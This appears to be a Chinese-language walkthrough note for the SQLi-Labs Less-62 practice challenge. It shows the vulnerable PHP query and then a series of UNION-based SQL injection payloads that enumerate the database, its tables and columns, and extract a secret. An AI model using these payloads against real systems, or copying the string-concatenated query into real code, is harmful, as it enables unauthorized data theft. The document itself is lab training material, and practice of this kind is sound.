# SQLi-Labs Less-62 Challenge-9 通关笔记

> Challenge-9 = **单引号 + 括号**，但**没有报错输出**。
>
> 这一关只能用 union 或盲注。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-62 (Challenge-9) |
| 地址 | `http://localhost/sqli-labs/Less-62/` |
| 闭合 | **`')`** |
| 报错 | ❌ 没有 |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id=('$id') LIMIT 0,1";

if($row){
    $unames = array(...);
    echo 'Your Login name : '. $unames[$row['id']];
}
// 没有 mysqli_error
```

---

## 三、payload

```
# 确认（没有报错，只能看有没有数据）
?id=-1') union select 0,2,3 -- 
# → Login name : Dumb

# 库名
?id=-1') union select 0,database(),3 -- 

# 表名
?id=-1') union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1') union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1') union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- **没有报错**，别指望 `updatexml` 能回显
- 只能靠 union 直接取
- 第一列给 0

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `')` |
| 报错 | 无 |
| 手法 | union（`select 0,...`） |
